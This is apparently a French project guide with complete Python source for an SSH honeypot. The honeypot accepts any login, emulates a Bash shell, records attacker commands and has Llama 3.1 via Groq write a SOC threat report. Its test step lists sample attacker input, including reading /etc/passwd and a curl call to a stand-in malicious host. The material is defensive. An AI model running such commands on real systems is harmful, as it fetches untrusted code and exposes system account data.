Honeypot SSH Intelligent et Analyseur de Menaces par Intelligence Artificielle
Description du Projet
Ce projet consiste en la mise en place d'un Honeypot SSH (un serveur piège) développé en Python. Il simule un système d'exploitation Ubuntu vulnérable afin d'attirer des bots automatisés, des scripts automatisés ou des attaquants humains.

Le système fonctionne en plusieurs phases :

Écoute et Authentification : Le serveur écoute sur un port réseau spécifique (port 2222) et accepte toutes les tentatives d'authentification par mot de passe sans vérifier leur validité, afin d'inciter l'attaquant à poursuivre son intrusion.

Émulation de Shell : Une fois connecté, l'attaquant se retrouve face à un faux terminal interactif imitant une invite de commande Bash Linux standard. Toutes les frappes de touches et commandes saisies sont capturées en temps réel dans une variable de session.

Analyse comportementale automatisée : Dès que l'attaquant clôture sa session (commande exit ou déconnexion brute), le Honeypot extrait la liste des commandes exécutées et transmet l'ensemble du contexte à un modèle de langage (Llama 3.1 via l'API Groq).

Génération de Threat Intelligence : L'intelligence artificielle analyse la séquence d'actions et génère un rapport qualitatif pour l'équipe de sécurité (SOC) détaillant le type d'attaquant, son objectif probable, le niveau de risque et les mesures de correction recommandées.

Commandes d'installation et d'exécution étape par étape
Toutes les commandes suivantes doivent être exécutées dans le terminal Linux.

Étape 1 : Création du dossier de travail
Bash
mkdir ~/honeypot-ia
cd ~/honeypot-ia
Étape 2 : Installation des dépendances Python
Bash
pip3 install paramiko groq --break-system-packages
Étape 3 : Génération de la clé RSA d'hôte SSH
Cette clé est indispensable pour permettre au serveur Paramiko de négocier le protocole SSH avec les clients distants.

Bash
ssh-keygen -t rsa -b 2048 -f server.key -N ""
Étape 4 : Exclusions pour Git
Afin d'éviter d'exposer la clé privée d'hôte sur un dépôt distant, création du fichier .gitignore :

Bash
echo "server.key" > .gitignore
Étape 5 : Lancement du serveur Honeypot
Remplacez la valeur gsk_VOTRE_CLE_GROQ par votre clé d'API personnelle issue de la plateforme Groq.

Bash
GROQ_API_KEY="gsk_VOTRE_CLE_GROQ" python3 honeypot_ia.py
Étape 6 : Simulation d'une attaque (dans un second terminal)
Pour tester le comportement du piège depuis la même machine ou depuis un hôte distant :

Bash
ssh admin@127.0.0.1 -p 2222
Une fois connecté sur le faux terminal, saisissez des commandes d'exploration puis quittez la session :

Bash
whoami
cat /etc/passwd
curl http://malicious-site.com/script.sh
exit
Code source complet : honeypot_ia.py
Python
import socket
import threading
import os
import sys
import paramiko
from groq import Groq

# Chargement de la cle RSA d'hote generee localement
HOST_KEY = paramiko.RSAKey(filename='server.key')

# Configuration du client API Groq
GROQ_API_KEY = os.getenv("GROQ_API_KEY")
client = Groq(api_key=GROQ_API_KEY) if GROQ_API_KEY else None

def analyser_attaquant_avec_ia(ip_attaquant, username, password, commandes):
    """Envoie la session capturée au modèle de langage pour analyse de menace."""
    if not client:
        print("[!] Clé GROQ_API_KEY non trouvée. Analyse IA ignorée.")
        return

    prompt = f"""
    En tant qu'Analyste Cyber et Threat Hunter au sein d'un SOC, analysez cette session enregistrée par notre Honeypot SSH.

    DÉTAILS DE LA SESSION :
    - IP Attaquant : {ip_attaquant}
    - Identifiants tentés : Username = '{username}', Password = '{password}'
    - Commandes exécutées par l'attaquant :
    {commandes}

    Fournis un rapport d'analyse structuré comprenant :
    1. Profil de l'attaquant (Script Kiddie, Bot automatisé, Attaquant ciblé).
    2. Intention & Objectif (Reconnaissance, Téléchargement de Malware, Escalade de privilèges).
    3. Niveau de menace (Faible / Moyen / Élevé / Critique).
    4. Recommandation d'action rapide pour le SOC (Blocage IP, surveillance réseau, etc.).
    """

    print("\n[IA GROQ] Analyse de la session en cours...")
    try:
        response = client.chat.completions.create(
            messages=[{"role": "user", "content": prompt}],
            model="llama-3.1-8b-instant",
        )
        print("\n" + "="*50)
        print("RAPPORT D'ANALYSE DE MENACE HONEYPOT")
        print("="*50)
        print(response.choices[0].message.content)
        print("="*50 + "\n")
    except Exception as e:
        print(f"[!] Erreur lors de l'appel à l'API Groq : {e}")


class Server(paramiko.ServerInterface):
    def __init__(self, client_address):
        self.client_address = client_address
        self.username = ""
        self.password = ""

    def check_channel_request(self, kind, chanid):
        if kind == 'session':
            return paramiko.OPEN_SUCCEEDED
        return paramiko.OPEN_FAILED_ADMINISTRATIVELY_PROHIBITED

    def check_auth_password(self, username, password):
        self.username = username
        self.password = password
        print(f"[HONEYPOT] Tentative de connexion de {self.client_address[0]} avec User: '{username}' | Pass: '{password}'")
        return paramiko.AUTH_SUCCESSFUL

    def check_channel_shell_request(self, channel):
        return True

    def check_channel_pty_request(self, channel, term, modes, height, width, pixelwidth, pixelheight):
        return True


def handle_connection(client_soc, client_addr):
    transport = paramiko.Transport(client_soc)
    transport.add_server_key(HOST_KEY)
    server = Server(client_addr)

    try:
        transport.start_server(server=server)
    except paramiko.SSHException:
        print("[!] Échec de la négociation SSH.")
        return

    chan = transport.accept(20)
    if chan is None:
        print("[!] Aucun canal ouvert par le client.")
        return

    chan.send("Welcome to Ubuntu 22.04 LTS (GNU/Linux 5.15.0-88-generic x86_64)\r\n\r\n")
    
    commandes_capturees = []
    buffer = ""

    chan.send("user@ubuntu:~$ ")
    
    while True:
        try:
            char = chan.recv(1024).decode('utf-8', errors='ignore')
            if not char:
                break

            for c in char:
                if c in ['\r', '\n']:
                    chan.send('\r\n')
                    cmd = buffer.strip()
                    if cmd:
                        commandes_capturees.append(cmd)
                        print(f"[COMMAND CAPTURED] {client_addr[0]} > {cmd}")
                        
                        if cmd.lower() in ["exit", "quit"]:
                            chan.send("Bye!\r\n")
                            chan.close()
                            break
                        
                        chan.send(f"bash: {cmd}: command not found\r\n")
                    
                    buffer = ""
                    if not chan.closed:
                        chan.send("user@ubuntu:~$ ")
                elif c in ['\x7f', '\x08']:
                    if len(buffer) > 0:
                        buffer = buffer[:-1]
                        chan.send('\b \b')
                else:
                    buffer += c
                    chan.send(c)

            if chan.closed:
                break

        except Exception:
            break

    chan.close()
    transport.close()
    print(f"[HONEYPOT] Déconnexion de {client_addr[0]}.")

    if commandes_capturees:
        analyser_attaquant_avec_ia(
            client_addr[0], 
            server.username, 
            server.password, 
            "\n".join(commandes_capturees)
        )


def main():
    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    sock.bind(('0.0.0.0', 2222))
    sock.listen(100)

    print("="*60)
    print("HONEYPOT SSH INTELLIGENT ACTIF (PORT 2222)")
    print("En attente de tentatives d'intrusion...")
    print("="*60)

    while True:
        client_soc, client_addr = sock.accept()
        t = threading.Thread(target=handle_connection, args=(client_soc, client_addr))
        t.start()

if __name__ == "__main__":
    main()
